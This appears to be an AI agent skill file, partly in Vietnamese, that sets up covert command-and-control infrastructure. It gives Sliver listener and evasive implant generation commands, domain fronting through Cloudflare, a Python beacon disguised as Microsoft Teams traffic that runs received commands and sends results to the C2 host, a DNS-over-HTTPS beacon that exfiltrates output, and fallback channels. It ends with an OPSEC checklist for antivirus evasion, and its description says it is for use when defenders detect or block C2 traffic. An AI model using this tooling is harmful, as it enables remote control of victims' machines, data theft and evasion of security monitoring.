---
name: c2-infra
description: "Invoke this skill when C2 traffic is being detected or blocked. Sets up domain fronting via CDN (Cloudflare/Azure), HTTP/S traffic profiles that mimic legitimate software (Teams, OneDrive, Slack), DNS-over-HTTPS C2, and fallback channel chaining. Makes Sliver/MSF callbacks look like normal enterprise traffic."
---

# c2-infra: covert C2 channel setup

## Problem

```
Raw C2: victim → 103.x.x.x:8888 (ARTEX) → flagged by firewall/proxy
              "Unknown IP, non-standard port, suspicious TLS cert"

Covert C2: victim → cdn.microsoft.com (Cloudflare) → ARTEX
                  "Looks like Microsoft traffic" ✓
```

---

## A. Domain Fronting qua Cloudflare

**Concept**: Dùng domain hợp lệ trên CDN làm "mặt tiền". Request có Host header thật nhưng SNI là domain CDN hợp lệ.

```bash
# Cần: 1 domain Bi kiểm soát đứng sau Cloudflare
# Ví dụ: artex-cdn.pgx.com.vn → proxy đến ARTEX server

# Bước 1: Cloudflare setup
# - Thêm DNS A record: artex-cdn.pgx.com.vn → ARTEX_IP
# - Enable Cloudflare proxy (orange cloud)
# - SSL mode: Full

# Bước 2: Cấu hình Sliver dùng HTTP listener qua CDN
FRONT_DOMAIN="artex-cdn.pgx.com.vn"
ARTEX_IP="ARTEX_PUBLIC_IP"

# Tạo HTTP C2 profile imitating CDN traffic
cat > /workspace/c2/http-profile.json << 'EOF'
{
  "headers": {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Cache-Control": "max-age=0"
  },
  "urls": [
    "/api/v1/telemetry",
    "/cdn-cgi/rum",
    "/static/js/app.js",
    "/assets/images/logo.png",
    "/api/analytics/event"
  ],
  "poll_interval": "45s",
  "poll_jitter": "30s",
  "max_errors": 10
}
EOF

# Bước 3: Sliver HTTPS listener với custom domain
mkdir -p /workspace/c2/
echo "https
cert /workspace/c2/front.crt
key /workspace/c2/front.key
lhost $FRONT_DOMAIN
lport 443
exit" | sliver-client --config /sliver-data/operator.cfg

# Bước 4: Generate implant trỏ đến CDN domain (không phải raw IP)
echo "generate --https $FRONT_DOMAIN:443 \
  --os windows --arch amd64 \
  --evasion \
  --name cdn-implant \
  --save /workspace/payloads/cdn-implant.exe
exit" | sliver-client --config /sliver-data/operator.cfg

echo "[+] Implant traffic: victim → $FRONT_DOMAIN → Cloudflare → ARTEX"
echo "[+] Firewall logs: 'TLS to cdn.pgx.com.vn' (legit-looking)"
```

---

## B. Traffic Profile — giả dạng Microsoft Teams

```python
#!/usr/bin/env python3
"""teams-profile.py — C2 beacon imitate Teams heartbeat traffic"""
import requests, base64, time, json, hashlib, os, random

# C2 server endpoint
C2_HOST = "artex-cdn.pgx.com.vn"
C2_PORT = 443
BEACON_ID = hashlib.md5(os.urandom(8)).hexdigest()[:8]

# Teams-like headers
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) SkypeTeams/1.4.00.6908",
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US",
    "Content-Type": "application/json",
    "X-MS-Client-Version": "1.4.00.6908",
    "X-MS-Scenario-Id": "1234",
    "X-MS-Session-Id": BEACON_ID,
    "Origin": "https://teams.microsoft.com",
    "Referer": "https://teams.microsoft.com/",
}

def beacon_check_in():
    """Check in to C2 server disguised as Teams heartbeat"""
    payload = {
        "event": "heartbeat",
        "clientId": BEACON_ID,
        "ts": int(time.time()),
        "version": "1.4.00.6908",
    }
    
    try:
        r = requests.post(
            f"https://{C2_HOST}/api/v1/presence",
            json=payload,
            headers=HEADERS,
            timeout=10,
            verify=True  # use real cert (via Cloudflare)
        )
        
        if r.status_code == 200:
            resp = r.json()
            # Command hidden in "config" field
            cmd_b64 = resp.get("config", {}).get("updateUrl", "")
            if cmd_b64:
                cmd = base64.b64decode(cmd_b64).decode()
                return cmd
    except:
        pass
    return None

def send_result(output):
    """Send command output disguised as Teams log upload"""
    payload = {
        "logType": "diagnostic",
        "sessionId": BEACON_ID,
        "logs": base64.b64encode(output.encode()).decode(),  # output hidden here
        "timestamp": int(time.time()),
    }
    requests.post(
        f"https://{C2_HOST}/api/v1/diagnostics/upload",
        json=payload,
        headers=HEADERS,
        timeout=10,
        verify=True
    )

# Jitter beacon (không đều đặn — tránh pattern detection)
while True:
    cmd = beacon_check_in()
    if cmd:
        result = os.popen(cmd).read()
        send_result(result)
    
    # Jitter: 30-90 giây (không phải đúng interval)
    sleep_time = random.randint(30, 90)
    time.sleep(sleep_time)
```

---

## C. DNS-over-HTTPS C2

```bash
# Dùng DoH để tunnel C2 — traffic nhìn như HTTPS đến 1.1.1.1 / 8.8.8.8
# Rất khó block vì block DoH = block internet resolution

# Setup: ARTEX làm authoritative DNS cho subdomain
# Mọi query đến *.c2.pgx.com.vn → ARTEX

EXFIL_DOMAIN="c2.pgx.com.vn"

# Victim side: query DNS qua DoH, encode command trong subdomain
python3 - << 'EOF'
import base64, requests, time, os

DOH_URL = "https://1.1.1.1/dns-query"  # Cloudflare DoH — không bị block
C2_DOMAIN = "c2.pgx.com.vn"
BEACON_ID = "beacon01"

def doh_query(subdomain):
    """Query DNS qua DoH — returns TXT record"""
    fqdn = f"{subdomain}.{C2_DOMAIN}"
    r = requests.get(DOH_URL,
        params={"name": fqdn, "type": "TXT"},
        headers={"Accept": "application/dns-json"},
        timeout=5
    )
    data = r.json()
    answers = data.get("Answer", [])
    if answers:
        return answers[0].get("data", "").strip('"')
    return None

def send_data_via_dns(data_str):
    """Send data by encoding into subdomain of DNS query"""
    encoded = base64.b32encode(data_str.encode()).decode().lower().rstrip("=")
    # Split into 50-char chunks (DNS label limit)
    chunks = [encoded[i:i+50] for i in range(0, len(encoded), 50)]
    for i, chunk in enumerate(chunks):
        is_last = "e" if i == len(chunks)-1 else "c"
        query_sub = f"{BEACON_ID}.{i}.{chunk}.{is_last}"
        doh_query(query_sub)  # data rides in the query name

# Beacon check-in
cmd_txt = doh_query(f"{BEACON_ID}.cmd")
if cmd_txt:
    result = os.popen(cmd_txt).read()
    send_data_via_dns(result)
EOF
```

---

## D. Fallback channel chain

```bash
# ARTEX configure implant với multiple fallback channels
# Primary: HTTPS to CDN → Secondary: DNS → Tertiary: HTTP port 80

# Sliver multi-channel implant
echo "generate \
  --https $FRONT_DOMAIN:443 \
  --http $FRONT_DOMAIN:80 \
  --dns $C2_DOMAIN \
  --os windows --arch amd64 \
  --evasion \
  --reconnect 60 \
  --max-errors 1000 \
  --name fallback-implant \
  --save /workspace/payloads/fallback.exe
exit" | sliver-client --config /sliver-data/operator.cfg

# Implant logic:
# 1. Try HTTPS to CDN (port 443) → blocked?
# 2. Try HTTP to CDN (port 80) → blocked?
# 3. Try DNS C2 → almost never blocked

echo "[+] Fallback chain: HTTPS → HTTP → DNS"
```

---

## E. Sleep + jitter (tránh beacon pattern detection)

```python
# NDR (Network Detection & Response) phát hiện C2 bằng:
# - Beacon interval đều đặn (60.000ms mỗi lần)
# - Persistent connection đến IP lạ
# - Bất thường về data size

# Counter-measures:

SLEEP_BASE = 60      # giây
JITTER_PCT = 50      # ±50% jitter
WORK_HOURS = (8, 20) # chỉ beacon giờ làm việc (8AM-8PM)

import random, time, datetime

def sleep_jitter():
    hour = datetime.datetime.now().hour
    
    # Ngoài giờ làm việc: sleep dài hơn nhiều
    if not (WORK_HOURS[0] <= hour <= WORK_HOURS[1]):
        return SLEEP_BASE * 10  # beacon cứ 10 phút ngoài giờ
    
    jitter = random.uniform(1 - JITTER_PCT/100, 1 + JITTER_PCT/100)
    return int(SLEEP_BASE * jitter)

# Sliver set sleep/jitter
echo "use IMPLANT_NAME
sleep 60s 50
exit" | sliver-client --config /sliver-data/operator.cfg
# → Beacon mỗi 30-90 giây (random) thay vì đúng 60s
```

---

## F. OPSEC checklist trước khi deploy

```
[ ] C2 domain có SSL cert hợp lệ (Let's Encrypt qua Cloudflare)
[ ] C2 domain categorized là "Technology/CDN" (không phải "New Domain")
[ ] Domain age > 30 ngày (mua trước)
[ ] User-Agent match payload OS
[ ] Implant compiled với fresh cert (không tái dùng cert cũ)
[ ] Sleep/jitter được set
[ ] Implant size > 1MB (AV ít scan file lớn hơn)
[ ] Kill date set (implant tự die sau N ngày)
[ ] Staging: stager nhỏ, stage2 lớn (download sau khi bypass AV)
```
